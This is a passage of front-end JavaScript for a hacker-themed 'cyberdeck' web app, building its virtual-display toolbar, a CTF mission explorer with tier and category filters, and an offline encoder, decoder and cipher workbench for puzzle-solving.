          SEC.el('span', { className: 'hud-diode hud-diode--emerald' }),
          SEC.el('span', { text: 'CYBERDECK OS v12.2 // V-DISPLAY • ALL APPS UP-TO-DATE' })
        ]),
        SEC.el('div', { className: 'cmd-action-row' }, [
          SEC.el('button', {
            type: 'button',
            id: 'cmd-vscreen-conky-btn',
            className: 'cmd-mini-btn cmd-mini-btn--ok',
            title: 'Toggle CyberConky v3.5.2 Live Telemetry HUD (Desktop & Mobile)',
            onClick: () => {
              if (isCompactViewport()) {
                vConkyEl.classList.remove('is-hidden');
                vConkyEl.classList.toggle('is-mobile-open');
              } else {
                vDispCfg.showConky = !vDispCfg.showConky;
                saveVDispCfg();
                applyVDisplayConfigToDom();
              }
              playDeckSfx('tty-key');
            }
          }, [buildHudSvgIcon('vhud-sysmon', 'sm', 'emerald'), SEC.el('span', { text: ' CONKY' })]),
          SEC.el('button', {
            type: 'button',
            id: 'cmd-vscreen-leak-btn',
            className: 'cmd-mini-btn cmd-mini-btn--amber',
            title: '1-Click My Identity, IP, ISP, WebRTC, Fingerprint & GPS Leak Inspector',
            onClick: () => launchVirtualApp('vleak')
          }, [buildHudSvgIcon('vleak', 'sm', 'amber'), SEC.el('span', { text: ' LEAK CHECK' })]),
          SEC.el('button', {
            type: 'button',
            id: 'cmd-vscreen-browser-btn',
            className: 'cmd-mini-btn cmd-mini-btn--ok',
            title: 'Open Built-In Multi-Tab CyberBrowser v3.3 (Live Search & Reader) Inside Virtual Display',
            onClick: () => launchVirtualApp('vbrowser')
          }, [buildHudSvgIcon('vbrowser', 'sm', 'emerald'), SEC.el('span', { text: ' BROWSER' })]),
          SEC.el('button', {
            type: 'button',
            id: 'cmd-vscreen-cctv-btn',
            className: 'cmd-mini-btn cmd-mini-btn--ok',
            title: 'Open Cyber CCTV (Visitor: 6 Live Public Cams • Admin: 90+ Global Matrix)',
            onClick: () => launchVirtualApp('vcctv')
          }, [buildHudSvgIcon('vcctv', 'sm', 'emerald'), SEC.el('span', { text: ' CCTV' })]),
          SEC.el('button', {
            type: 'button',
            id: 'cmd-vscreen-anon-btn',
            className: 'cmd-mini-btn cmd-mini-btn--amber',
            title: 'Open Cyber Anonymous Mode — Switch & Rotate Live Session Identity',
            onClick: () => launchVirtualApp('vanon')
          }, [buildHudSvgIcon('vanon', 'sm', 'amber'), SEC.el('span', { text: ' ANON' })]),
          SEC.el('button', {
            type: 'button',
            id: 'cmd-vscreen-world-btn',
            className: 'cmd-mini-btn cmd-mini-btn--ok',
            title: 'Run Live God\'s Eye Real 3D Spherical Earth Inside Virtual Screen Display',
            onClick: () => launchVirtualWorldTool('', 'satellite-3d')
          }, [buildHudSvgIcon('vworld', 'sm', 'emerald'), SEC.el('span', { text: ' WORLD 3D' })]),
          SEC.el('button', {
            type: 'button',
            id: 'cmd-vscreen-wof-btn',
            className: 'cmd-mini-btn cmd-mini-btn--amber',
            title: 'Open Official Wall of Fame — Verified Cybersecurity Biographies & Live Challenger Ranks (Zero IP Leak)',
            onClick: () => launchVirtualApp('vwof')
          }, [buildHudSvgIcon('vwof', 'sm', 'amber'), SEC.el('span', { text: ' WALL OF FAME' })]),
          SEC.el('button', {
            type: 'button',
            className: 'cmd-mini-btn',
            title: 'Open 32 CyberAudit Studio WebSec & Network Analyzer',
            onClick: () => launchVirtualApp('vaudit')
          }, [buildHudSvgIcon('vaudit', 'sm', 'emerald'), SEC.el('span', { text: ' AUDIT' })]),
          SEC.el('button', {
            type: 'button',
            className: 'cmd-mini-btn',
            title: 'Open 22 Control Center (Themes, AndroidOS Transitions & Comfort Scale)',
            onClick: () => launchVirtualApp('vcontrol')
          }, [buildHudSvgIcon('vcontrol', 'sm', ''), SEC.el('span', { text: ' CTRL' })]),
          vBezelThemeSelect,
          SEC.el('button', {
            type: 'button',
            id: 'cmd-vscreen-bg-btn',
            className: 'cmd-mini-btn',
            title: 'Upload Custom Image (.png/.jpg/.jpeg) or Looping Video (.mp4) Background for Virtual Screen',
            onClick: (e) => {
              e.stopPropagation();
              vBgStudioOpen = !vBgStudioOpen;
              vBgStudioEl.classList.toggle('is-hidden', !vBgStudioOpen);
            }
          }, [buildHudSvgIcon('vbg', 'sm', ''), SEC.el('span', { text: ' BG' })]),
          vBezelResBtn,
          SEC.el('button', {
            type: 'button',
            className: 'cmd-mini-btn',
            text: 'TILE',
            title: 'Tile Open Virtual Windows Side-by-Side',
            onClick: () => tileVirtualWindows()
          }),
          SEC.el('button', {
            type: 'button',
            className: 'cmd-mini-btn',
            text: 'KBD',
            title: 'Toggle Mechanical RGB Keyboard over Virtual Display',
            onClick: () => toggleFloatingKeyboard()
          }),
          vBezelFullBtn,
          SEC.el('button', {
            type: 'button',
            id: 'cmd-vscreen-hide-btn',
            className: 'cmd-mini-btn cmd-mini-btn--amber',
            text: 'HIDE ×',
            title: 'Hide Optional Virtual Screen Display',
            onClick: () => toggleVirtualDisplay(false)
          })
        ])
      ]),
      vStageEl,
      vBgStudioEl,
      vTrayVolPopEl,
      vTrayNetPopEl,
      vStartMenuEl,
      vLockScreenEl,
      vBootOverlayEl,
      SEC.el('div', { className: 'cmd-vtaskbar' }, [
        vTaskbarPillsEl,
        SEC.el('div', { className: 'cmd-vtaskbar__tray' }, [
          vTrayAnonBtn,
          vTrayStatsEl,
          vTrayNetBtn,
          vTrayVolBtn,
          vTrayDateEl,
          vTrayClockEl
        ])
      ])
    ]);
    syncAnonEverywhere();
    renderVTaskbarPills();
    applyVDisplayConfigToDom();

    function setVDisplayFullscreen(full) {
      vDisplayFull = Boolean(full);
      vDisplayVisible = true;
      vDisplayEl.classList.remove('is-hidden');
      vDisplayEl.classList.toggle('is-fullscreen', vDisplayFull);
      vBezelFullBtn.textContent = vDisplayFull ? '◧ EXIT FULL' : '⛶ FULL MODE';
      topVDisplayBtn.classList.add('is-active');
      if (vDisplayFull) {
        overlay.appendChild(vDisplayEl);
        if (stageWrap) stageWrap.classList.add('is-vdisp-mobile-hidden');
        if (isVAdmin() && !isCompactViewport()) ensureDefaultVirtualWindows();
      } else {
        if (!isVAdmin()) {
          toggleVirtualDisplay(false);
          return;
        }
        if (stageWrap) stageWrap.classList.remove('is-vdisp-mobile-hidden');
        if (vDisplayEl.parentNode === overlay) overlay.removeChild(vDisplayEl);
        if (activeDeckTab === 'vdisplay') {
          renderCompanionBody();
        }
      }
      requestAnimationFrame(() => applyVDisplayConfigToDom());
      saveVDisplaySessionState();
      playDeckSfx(vDisplayFull ? 'open' : 'tty-exec');
    }

    function toggleVirtualDisplay(forceShow, forceFull, forceBoot) {
      const wantShow = typeof forceShow === 'boolean' ? forceShow : !vDisplayVisible;
      if (!wantShow) {
        saveVDisplaySessionState(false);
        vDisplayVisible = false;
        vDisplayFull = false;
        vStartMenuOpen = false;
        vVolPopOpen = false;
        vNetPopOpen = false;
        finishVirtualOsBoot();
        if (stageWrap) stageWrap.classList.remove('is-vdisp-mobile-hidden');
        vStartMenuEl.classList.add('is-hidden');
        vTrayVolPopEl.classList.add('is-hidden');
        vTrayNetPopEl.classList.add('is-hidden');
        vStartBtn.classList.remove('is-active');
        vDisplayEl.classList.remove('is-fullscreen');
        vDisplayEl.classList.add('is-hidden');
        if (vDisplayEl.parentNode === overlay) overlay.removeChild(vDisplayEl);
        vBezelFullBtn.textContent = '⛶ FULL MODE';
        topVDisplayBtn.classList.remove('is-active');
        if (activeDeckTab === 'vdisplay') {
          activeDeckTab = 'shell';
          renderDeckTabs();
          renderCompanionBody();
        }
        playDeckSfx('close');
        return;
      }
      vDisplayVisible = true;
      topVDisplayBtn.classList.add('is-active');
      startDeckCanvasLoop();
      const nowD = new Date();
      syncVDisplayTray(`${String(nowD.getHours()).padStart(2, '0')}:${String(nowD.getMinutes()).padStart(2, '0')}:${String(nowD.getSeconds()).padStart(2, '0')}`, nowD);
      if (typeof hydrateVisitorIpTelemetry === 'function') hydrateVisitorIpTelemetry();
      const isVisitorOnly = !isVAdmin();
      const autoMobileFull = Boolean(forceFull) || isVisitorOnly || isCompactViewport();
      if (!isVisitorOnly) {
        if (!companionVisible) setCompanionOpen(true, 'vdisplay');
        else {
          activeDeckTab = 'vdisplay';
          renderDeckTabs();
          renderCompanionBody();
        }
      }
      if (autoMobileFull) setVDisplayFullscreen(true);
      requestAnimationFrame(() => applyVDisplayConfigToDom());
      playVirtualOsBoot(Boolean(forceBoot), () => {
        if (!isVisitorOnly && !isCompactViewport() && !vOpenWindows.size) ensureDefaultVirtualWindows();
        applyVDisplayConfigToDom();
        saveVDisplaySessionState(true);
      });
    }

    // ==================== 6-PANEL MULTI-HUD ANIMATED CTF LABYRINTH STAGE (DESKTOP LEFT + MOBILE DRAWER) ====================
    let ctfHudTimers = [];
    let ctfRadarInterval = null;
    let ctfDossierInterval = null;
    let ctfRadarTickIdx = 0;
    let ctfDossierIdx = 0;

    const ctfSealPills = [
      SEC.el('span', { className: 'cmd-ctf-seal-pill is-current', text: 'EASY 0/25' }),
      SEC.el('span', { className: 'cmd-ctf-seal-pill', text: 'NORM 0/30' }),
      SEC.el('span', { className: 'cmd-ctf-seal-pill', text: 'HARD 0/25' }),
      SEC.el('span', { className: 'cmd-ctf-seal-pill', text: 'ELITE 0/20' }),
      SEC.el('span', { className: 'cmd-ctf-seal-pill', text: 'RANK 0/9' })
    ];

    const ctfTty1Body = SEC.el('div', { className: 'cmd-ctf-mini-term__body' });
    const ctfTty2Body = SEC.el('div', { className: 'cmd-ctf-mini-term__body' });
    const ctfTty3Body = SEC.el('div', { className: 'cmd-ctf-mini-term__body' });
    const ctfTty4Body = SEC.el('div', { className: 'cmd-ctf-mini-term__body' });
    const ctfTty5Body = SEC.el('div', { className: 'cmd-ctf-mini-term__body' });
    const ctfTty6Body = SEC.el('div', { className: 'cmd-ctf-mini-term__body' });

    // Live Visitor Telemetry State for Upper Multi-HUD Ribbon (100% public client/visitor info)
    const ctfVisitorNet = {
      ip: 'RESOLVING...',
      loc: 'Detecting Region...',
      isp: 'Checking Network...',
      fetched: false
    };
    function getVisitorDeviceLabel() {
      const ua = String(navigator.userAgent || '');
      const os = /Windows/i.test(ua) ? 'Windows'
        : /Android/i.test(ua) ? 'Android'
        : /iPhone|iPad|iOS/i.test(ua) ? 'iOS'
        : /Mac OS X/i.test(ua) ? 'macOS'
        : /Linux/i.test(ua) ? 'Linux' : 'OS';
      const br = /Edg\//i.test(ua) ? 'Edge'
        : /Firefox\//i.test(ua) ? 'Firefox'
        : /Chrome\//i.test(ua) ? 'Chrome'
        : /Safari\//i.test(ua) ? 'Safari' : 'Browser';
      return `${os} • ${br} • ${global.innerWidth}×${global.innerHeight}`;
    }

    const ctfStatPointsVal = SEC.el('span', { className: 'cmd-ctf-stat-cell__v cmd-ctf-stat-cell__v--ok', text: `0 / ${CTF_TOTAL_XP_POOL.toLocaleString()} XP` });
    const ctfStatPointsSub = SEC.el('span', { className: 'cmd-ctf-stat-cell__sub', text: `SOLVED: 0/${CTF_QUEST_CHAIN.length} CHALLENGES` });
    const ctfStatXpFill = SEC.el('div', { className: 'cmd-ctf-xp-fill' });

    const ctfStatPhaseVal = SEC.el('span', { className: 'cmd-ctf-stat-cell__v cmd-ctf-stat-cell__v--warn', text: 'PHASE 1 // EASY TIER' });
    const ctfStatPhaseSub = SEC.el('span', { className: 'cmd-ctf-stat-cell__sub', text: 'RANK 0 // SECURITY TRAINEE' });

    const ctfStatActiveVal = SEC.el('span', { className: 'cmd-ctf-stat-cell__v', text: 'CTF-001 [EASY] +100XP' });
    const ctfStatActiveSub = SEC.el('span', { className: 'cmd-ctf-stat-cell__sub', text: 'Click to inspect active quest in TTY0' });

    const ctfStatIpVal = SEC.el('span', { className: 'cmd-ctf-stat-cell__v', text: 'IP: RESOLVING...' });
    const ctfStatIpSub = SEC.el('span', { className: 'cmd-ctf-stat-cell__sub', text: getVisitorDeviceLabel() });

    const ctfDockToggleBtns = [];
    const ctfMiniTerms = [];
    const ctfPanelDefs = [
      { slot: 1, key: 'TTY1', title: 'TTY1 // CTF LADDER', tag: 'R0 → R9', tagCls: 'cmd-ctf-mini-term__tag--ok', body: ctfTty1Body, sweep: false },
      { slot: 2, key: 'TTY2', title: 'TTY2 // ARENA & 21 TOOLS', tag: 'CLICK EXEC', tagCls: '', body: ctfTty2Body, sweep: false },
      { slot: 3, key: 'TTY3', title: 'TTY3 // LIVE SENSOR', tag: 'LIVE', tagCls: 'cmd-ctf-mini-term__tag--crit', body: ctfTty3Body, sweep: true },
      { slot: 4, key: 'TTY4', title: 'TTY4 // LAB EVIDENCE', tag: '14 FILES', tagCls: 'cmd-ctf-mini-term__tag--warn', body: ctfTty4Body, sweep: false },
      { slot: 5, key: 'TTY5', title: 'TTY5 // ACTIVE OPS', tag: `${CTF_TOTAL_XP_POOL.toLocaleString()} XP`, tagCls: 'cmd-ctf-mini-term__tag--ok', body: ctfTty5Body, sweep: true },
      { slot: 6, key: 'TTY6', title: 'TTY6 // WORLD & RANKS', tag: 'UNLOCK', tagCls: 'cmd-ctf-mini-term__tag--crit', body: ctfTty6Body, sweep: false }
    ];

    function syncDockButtonStates() {
      ctfMiniTerms.forEach((panel, idx) => {
        const btn = ctfDockToggleBtns[idx];
        if (!btn) return;
        const isHidden = panel.classList.contains('is-hidden-slot');
        btn.classList.toggle('is-on', !isHidden);
        btn.classList.toggle('is-off', isHidden);
        btn.setAttribute('aria-pressed', String(!isHidden));
      });
    }

    function setPanelHidden(idx, hide) {
      const panel = ctfMiniTerms[idx];
      if (!panel) return;
      if (hide) panel.classList.remove('is-popout');
      panel.classList.toggle('is-hidden-slot', hide);
      if (!hide) panel.classList.add('is-popped');
      playHudSfx('tty-key');
      syncDockButtonStates();
    }

    function togglePanelPopout(idx) {
      const panel = ctfMiniTerms[idx];
      if (!panel) return;
      const willPop = !panel.classList.contains('is-popout');
      ctfMiniTerms.forEach((p) => p.classList.remove('is-popout'));
      if (ctfExplorerPopEl) ctfExplorerPopEl.classList.add('is-hidden');
      if (willPop) {
        panel.classList.remove('is-collapsed', 'is-hidden-slot');
        panel.classList.add('is-popped', 'is-popout');
      }
      playHudSfx(willPop ? 'open' : 'close');
      syncDockButtonStates();
    }

    ctfPanelDefs.forEach((pdef, idx) => {
      const collapseBtn = SEC.el('button', {
        type: 'button',
        className: 'cmd-ctf-win-btn',
        text: '−',
        'aria-label': `Collapse or expand ${pdef.key}`,
        title: `Collapse / Expand ${pdef.key}`,
        onClick: () => {
          const panel = ctfMiniTerms[idx];
          if (!panel) return;
          panel.classList.remove('is-popout');
          const next = !panel.classList.contains('is-collapsed');
          panel.classList.toggle('is-collapsed', next);
          collapseBtn.textContent = next ? '+' : '−';
          playHudSfx('tty-key');
        }
      });
      const popBtn = SEC.el('button', {
        type: 'button',
        className: 'cmd-ctf-win-btn',
        text: '⤢',
        'aria-label': `Pop out or dock ${pdef.key}`,
        title: `Pop-Out / Dock ${pdef.key}`,
        onClick: () => togglePanelPopout(idx)
      });
      const hideBtn = SEC.el('button', {
        type: 'button',
        className: 'cmd-ctf-win-btn cmd-ctf-win-btn--close',
        text: '×',
        'aria-label': `Hide ${pdef.key}`,
        title: `Hide ${pdef.key} (unhide from upper dock)`,
        onClick: () => setPanelHidden(idx, true)
      });

      const children = [
        SEC.el('div', { className: 'cmd-ctf-mini-term__bar' }, [
          SEC.el('span', { className: 'cmd-ctf-mini-term__title', text: pdef.title, title: pdef.title }),
          SEC.el('div', { className: 'cmd-ctf-mini-term__right' }, [
            SEC.el('span', { className: `cmd-ctf-mini-term__tag${pdef.tagCls ? ` ${pdef.tagCls}` : ''}`, text: pdef.tag }),
            collapseBtn,
            popBtn,
            hideBtn
          ])
        ])
      ];
      if (pdef.sweep) {
        children.push(SEC.el('div', { className: 'cmd-ctf-sweep-track' }, [SEC.el('div', { className: 'cmd-ctf-sweep-fill' })]));
      }
      children.push(pdef.body);
      const panelEl = SEC.el('article', { className: 'cmd-ctf-mini-term', 'data-hud-slot': String(pdef.slot) }, children);
      panelEl._collapseBtn = collapseBtn;
      ctfMiniTerms.push(panelEl);

      const dockBtn = SEC.el('button', {
        type: 'button',
        className: 'cmd-ctf-dock-btn is-on',
        text: pdef.key,
        'aria-pressed': 'true',
        title: `Show / Hide ${pdef.key}`,
        onClick: () => setPanelHidden(idx, !ctfMiniTerms[idx].classList.contains('is-hidden-slot'))
      });
      ctfDockToggleBtns.push(dockBtn);
    });

    // Interactive Pop-Out 250-Mission 9-Category Explorer Modal inside Multi-HUD Stage
    let ctfExplorerFilter = 'all';
    let ctfExplorerCatFilter = 'ALL';
    const ctfExplorerListEl = SEC.el('div', { className: 'cmd-ctf-explorer-list' });
    const ctfExplorerFilterBtns = [];
    const ctfExplorerCatBtns = [];
    let ctfExplorerHideSolved = false;
    function renderCtfExplorerModal() {
      ctfExplorerListEl.textContent = '';
      const solvedSet = new Set(ctfQuestState.solvedQuests);
      const active = getActiveQuest();
      const filtered = CTF_QUEST_CHAIN.filter((q) => {
        if (ctfExplorerFilter === 'bounty') {
          if (q.num < 136 || q.num > 185) return false;
        } else if (ctfExplorerFilter === 'live') {
          if (q.missionType !== 'live-action') return false;
        } else if (ctfExplorerFilter !== 'all' && q.tier !== ctfExplorerFilter) {
          return false;
        }
        if (ctfExplorerCatFilter !== 'ALL' && (q.category || '') !== ctfExplorerCatFilter) {
          return false;
        }
        if (ctfExplorerHideSolved && solvedSet.has(q.id)) return false;
        return true;
      });
      if (!filtered.length) {
        ctfExplorerListEl.appendChild(SEC.el('div', {
          className: 'cmd-ctf-qitem__meta',
          text: 'No missions match this Tier + Category filter. Try switching Tier to "ALL" or disabling "HIDE SOLVED".'
        }));
      }
      filtered.forEach((q) => {
        const solved = solvedSet.has(q.id);
        const unlocked = isQuestUnlocked(q);
        const isAct = active && active.id === q.id;
        const modeLabel = q.missionType === 'live-action' ? '⚡ LIVE CMD' : '🎯 LAB CTF';
        const item = SEC.el('button', {
          type: 'button',
          className: `cmd-ctf-qitem${solved ? ' is-solved' : ''}${isAct ? ' is-active' : ''}`,
          disabled: !unlocked,
          onClick: () => {
            if (ctfExplorerPopEl) ctfExplorerPopEl.classList.add('is-hidden');
            runFromHudChip(`hop ${q.num}`);
          }
        }, [
          SEC.el('div', { className: 'cmd-ctf-qitem__top' }, [
            SEC.el('span', { text: `${solved ? '✓' : (unlocked ? (isAct ? '►' : (q.missionType === 'live-action' ? '⚡' : '🎯')) : '🔒')} ${q.id} [${q.tierLabel}] • ${q.category || q.domain}` }),
            solved
              ? SEC.el('span', { className: 'cmd-ctf-solved-badge', text: `✓ SOLVED (+${q.xp} XP)` })
              : SEC.el('span', { text: unlocked ? `${modeLabel} • +${q.xp} XP` : `RANK ${q.reqRank}+` })
          ]),
          SEC.el('div', { className: 'cmd-ctf-qitem__title', text: q.title }),
          SEC.el('div', { className: 'cmd-ctf-qitem__meta', text: `Feel: ${q.difficultyFeel || 'Tactical'} • ${q.domain} • Tool: ${q.toolHint || 'lab'}` })
        ]);
        ctfExplorerListEl.appendChild(item);
      });
      ctfExplorerFilterBtns.forEach((b) => {
        b.classList.toggle('is-on', b.getAttribute('data-qtier') === ctfExplorerFilter);
      });
      ctfExplorerCatBtns.forEach((b) => {
        b.classList.toggle('is-on', b.getAttribute('data-qcat') === ctfExplorerCatFilter);
      });
    }

    ['all', 'easy', 'normal', 'hard', 'elite', 'live', 'bounty'].forEach((tierKey) => {
      ctfExplorerFilterBtns.push(SEC.el('button', {
        type: 'button',
        className: `cmd-ctf-dock-btn${tierKey === 'all' ? ' is-on' : ''}`,
        'data-qtier': tierKey,
        text: tierKey === 'all'
          ? `ALL ${CTF_QUEST_CHAIN.length}`
          : (tierKey === 'live' ? '⚡ LIVE OPS' : (tierKey === 'bounty' ? '🐞 50 BOUNTIES' : tierKey.toUpperCase())),
        onClick: () => {
          ctfExplorerFilter = tierKey;
          if (tierKey === 'live' && ctfExplorerCatFilter !== 'ALL') {
            const hasAny = CTF_QUEST_CHAIN.some((q) => q.missionType === 'live-action' && q.category === ctfExplorerCatFilter);
            if (!hasAny) ctfExplorerCatFilter = 'ALL';
          }
          renderCtfExplorerModal();
        }
      }));
    });

    ['ALL', 'Web', 'Crypto', 'Forensics', 'OSINT', 'Reversing', 'Pwn', 'Stego', 'Misc', 'Mobile & Hardware'].forEach((catKey) => {
      ctfExplorerCatBtns.push(SEC.el('button', {
        type: 'button',
        className: `cmd-ctf-chip-btn${catKey === 'ALL' ? ' is-on' : ''}`,
        'data-qcat': catKey,
        text: catKey === 'ALL' ? 'ALL 9 CATS' : (catKey === 'Mobile & Hardware' ? 'MOBILE & HW' : catKey.toUpperCase()),
        onClick: () => {
          ctfExplorerCatFilter = catKey;
          renderCtfExplorerModal();
        }
      }));
    });

    const ctfHideSolvedBtn = SEC.el('button', {
      type: 'button',
      className: 'cmd-ctf-dock-btn',
      text: 'HIDE SOLVED',
      onClick: () => {
        ctfExplorerHideSolved = !ctfExplorerHideSolved;
        ctfHideSolvedBtn.classList.toggle('is-on', ctfExplorerHideSolved);
        ctfHideSolvedBtn.textContent = ctfExplorerHideSolved ? 'SHOW ALL' : 'HIDE SOLVED';
        renderCtfExplorerModal();
      }
    });

    const ctfExplorerPopEl = SEC.el('div', { className: 'cmd-ctf-explorer-pop is-hidden', role: 'dialog', 'aria-label': `${CTF_QUEST_CHAIN.length}-Mission 9-Category Explorer` }, [
      SEC.el('div', { className: 'cmd-ctf-explorer-head' }, [
        SEC.el('span', { text: `${CTF_QUEST_CHAIN.length}-MISSION FS-OS ARENA // 9 CATEGORIES • LIVE OPS + LAB CTFs` }),
        SEC.el('div', { className: 'cmd-ctf-dock-group' }, [
          ...ctfExplorerFilterBtns,
          ctfHideSolvedBtn,
          SEC.el('button', {
            type: 'button',
            className: 'cmd-ctf-dock-btn',
            text: '🧭 BEGINNER PATH',
            onClick: () => {
              ctfExplorerPopEl.classList.add('is-hidden');
              runFromHudChip('path');
            }
          }),
          SEC.el('button', {
            type: 'button',
            className: 'cmd-ctf-dock-btn cmd-ctf-dock-btn--accent',
            text: 'CLOSE ×',
            onClick: () => ctfExplorerPopEl.classList.add('is-hidden')
          })
        ])
      ]),
      SEC.el('div', { className: 'cmd-ctf-explorer-cats' }, ctfExplorerCatBtns),
      ctfExplorerListEl
    ]);

    // ==================== BUILT-IN OFFLINE CRYPTO, ENCODER, DECODER, ENCRYPTOR & DECRYPTOR LAB (55+ TOOLS!) ====================
    const codecOpSel = SEC.el('select', { className: 'cmd-ctf-select', 'aria-label': 'Select Encoder, Decoder, Encryptor, Decryptor or Forensic Analyzer' }, [
      ['autodecode', '✨ Auto-Decode Magic (8-Layer Recursive + Cipher Preview)'],
      ['hashid', '🔎 Hash / Cipher / Token / DB / Seed Identifier (25+ Formats)'],
      ['hash-verify', '🔑 Offline Hash Verifier (MD5/SHA-1/256/384/512 + Key Wordlist)'],
      ['hash', '♯ Hash All (SHA-256/384/512, SHA-1, MD5, CRC32, Adler32, FNV1a)'],
      ['hmac', '🔏 HMAC-SHA256 Sign (Secret in Key)'],
      ['hmac512', '🔏 HMAC-SHA512 Sign (Secret in Key)'],
      ['rot13', 'ROT13 Cipher (A-Z <-> N-M)'],
      ['rot5', 'ROT5 Digit Cipher (0-9)'],
      ['rot18', 'ROT18 Alphanumeric Cipher (ROT13 + ROT5)'],
      ['rot47', 'ROT47 Full ASCII Cipher (!-~)'],
      ['caesar', 'Caesar Shift (Key = Shift e.g. -7)'],
      ['caesar-brute', 'Caesar Brute-Force (All 25 Shifts)'],
      ['atbash', 'Atbash Mirror Cipher (A <-> Z)'],
      ['vigenere-dec', 'Vigenere -> Decrypt (Key Required)'],
      ['vigenere-enc', 'Vigenere -> Encrypt (Key Required)'],
      ['beaufort', 'Beaufort Polyalphabetic Cipher (Key Required)'],
      ['affine-dec', 'Affine Cipher -> Decrypt (Key: a,b e.g. 5,8)'],
      ['affine-enc', 'Affine Cipher -> Encrypt (Key: a,b e.g. 5,8)'],
      ['railfence-dec', 'Rail Fence -> Decrypt (Key = Rails e.g. 3)'],
      ['railfence-enc', 'Rail Fence -> Encrypt (Key = Rails e.g. 3)'],
      ['bacon-dec', 'Baconian Cipher (AAAAA..BABBB) -> Decode'],
      ['bacon-enc', 'Baconian Cipher -> Encode'],
      ['polybius-dec', 'Polybius Square (11..55) -> Decode'],
      ['polybius-enc', 'Polybius Square -> Encode'],
      ['a1z26-dec', 'A1Z26 (1-26) -> Decode'],
      ['a1z26-enc', 'A1Z26 -> Encode'],
      ['morse-dec', 'Morse Code -> Decode'],
      ['morse-enc', 'Morse Code -> Encode'],
      ['rev', 'Reverse String'],
      ['b64dec', 'Base64 / Base64URL -> Decode'],
      ['b64enc', 'Base64 -> Encode'],
      ['b32dec', 'Base32 (RFC 4648) -> Decode'],
      ['b32enc', 'Base32 -> Encode'],
      ['b58dec', 'Base58 (Bitcoin/Solana) -> Decode'],
      ['b58enc', 'Base58 -> Encode'],
      ['b85dec', 'Base85 / ASCII85 -> Decode'],
      ['b85enc', 'Base85 / ASCII85 -> Encode'],
      ['hex2txt', 'Hexadecimal -> Text'],
      ['txt2hex', 'Text -> Hexadecimal'],
      ['bin2txt', 'Binary (8-bit) -> Text'],
      ['txt2bin', 'Text -> Binary (8-bit)'],
      ['dec2txt', 'Decimal ASCII -> Text'],
      ['txt2dec', 'Text -> Decimal ASCII'],
      ['oct2txt', 'Octal -> Text'],
      ['txt2oct', 'Text -> Octal'],
      ['urldec', 'URL %XX -> Decode'],
      ['urlencode', 'URL -> Encode'],
      ['htmldec', 'HTML Entities -> Decode'],
      ['htmlenc', 'HTML Entities -> Encode'],
      ['unidec', 'Unicode \\uXXXX / \\xXX -> Decode'],
      ['unienc', 'Text -> Unicode \\uXXXX'],
      ['gzip-dec', 'Gzip (Base64) -> Decompress'],
      ['gzip-enc', 'Text -> Gzip (Base64) Compress'],
      ['xor', 'XOR Single/Repeating Key (Key: 0x2A or ASCII)'],
      ['xor-brute', 'XOR Brute-Force All 256 Single-Byte Keys (Auto-Scored!)'],
      ['rc4', 'RC4 Stream Cipher Encrypt/Decrypt (Key Required)'],
      ['aes-enc', 'AES-256-GCM Encrypt (Passphrase in Key)'],
      ['aes-dec', 'AES-256-GCM Decrypt (Passphrase in Key)'],
      ['aes-cbc-enc', 'AES-256-CBC Encrypt (Passphrase in Key)'],
      ['aes-cbc-dec', 'AES-256-CBC Decrypt (Passphrase in Key)'],
      ['cisco7', 'Cisco Type-7 Password -> Decode'],
      ['jwtdec', 'JWT Token -> Inspect Header & Payload'],
      ['bip39', '🪙 BIP-39 Mnemonic Seed Phrase -> Offline PBKDF2-SHA512 Inspector'],
      ['dbparse', '🗄 Database Connection String / DSN Security Auditor'],
      ['serial', '🔢 Serial / UUID / ULID / Unix-Windows Timestamp / Luhn Inspector'],
      ['iocs', '🎯 Extract IOCs (IPs, URLs, Emails, CVEs, SHA-256, MD5)'],
      ['entropy', '📊 Shannon Entropy & Ciphertext Randomness Analyzer']
    ].map(([v, t]) => SEC.el('option', { value: v, text: t })));
    const codecKeyIn = SEC.el('input', {
      type: 'text',
      className: 'cmd-ctf-input',
      placeholder: 'Optional Key / Shift / Passphrase / Wordlist (e.g. -7, 0x2A, CYBER, 5,8, secret)...'
    });
    const codecInArea = SEC.el('textarea', {
      className: 'cmd-codec-textarea',
      placeholder: 'Paste ANY ciphertext, ROT13/ROT47, Base64/32/58/85, Hex, Binary, JWT, Hash, Cisco-7, BIP-39 mnemonic, DB DSN, Serial/UUID, or raw dump here (100% offline in-browser)...'
    });
    const codecOutArea = SEC.el('textarea', {
      className: 'cmd-codec-textarea cmd-codec-textarea--out',
      readonly: 'readonly',
      placeholder: 'Decoded / Encrypted / Decrypted / Identified / Verified output appears here instantly...'
    });
    async function runCodecWorkbench(forceOp) {
      const op = forceOp || codecOpSel.value;
      const inp = codecInArea.value;
      const k = codecKeyIn.value.trim();
      if (!inp.trim()) { codecOutArea.value = 'Enter or paste text into Input first.'; return; }
      try {
        let out = '';
        if (op === 'autodecode') out = FS_CODEC.autoDecode(inp).steps.join('\n');
        else if (op === 'hashid') out = FS_CODEC.hashIdentify(inp);
        else if (op === 'hash-verify') out = await FS_CODEC.hashVerifyCandidates(inp, k);
        else if (op === 'b64dec') out = FS_CODEC.b64dec(inp);
        else if (op === 'b64enc') out = FS_CODEC.b64enc(inp);
        else if (op === 'b32dec') out = FS_CODEC.b32dec(inp);
        else if (op === 'b32enc') out = FS_CODEC.b32enc(inp);
        else if (op === 'b58dec') out = FS_CODEC.b58dec(inp);
        else if (op === 'b58enc') out = FS_CODEC.b58enc(inp);
        else if (op === 'b85dec') out = FS_CODEC.b85dec(inp);
        else if (op === 'b85enc') out = FS_CODEC.b85enc(inp);
        else if (op === 'hex2txt') out = FS_CODEC.hex2txt(inp);
        else if (op === 'txt2hex') out = FS_CODEC.txt2hex(inp);
        else if (op === 'bin2txt') out = FS_CODEC.bin2txt(inp);
        else if (op === 'txt2bin') out = FS_CODEC.txt2bin(inp);
        else if (op === 'dec2txt') out = FS_CODEC.dec2txt(inp);
        else if (op === 'txt2dec') out = FS_CODEC.txt2dec(inp);
        else if (op === 'oct2txt') out = FS_CODEC.oct2txt(inp);
        else if (op === 'txt2oct') out = FS_CODEC.txt2oct(inp);
        else if (op === 'urldec') out = FS_CODEC.urldec(inp);
        else if (op === 'urlencode') out = FS_CODEC.urlencode(inp);
        else if (op === 'htmldec') out = FS_CODEC.htmldec(inp);
        else if (op === 'htmlenc') out = FS_CODEC.htmlenc(inp);
        else if (op === 'unidec') out = FS_CODEC.unidec(inp);
        else if (op === 'unienc') out = FS_CODEC.unienc(inp);
        else if (op === 'gzip-dec') out = await FS_CODEC.gzipDecompressB64(inp);
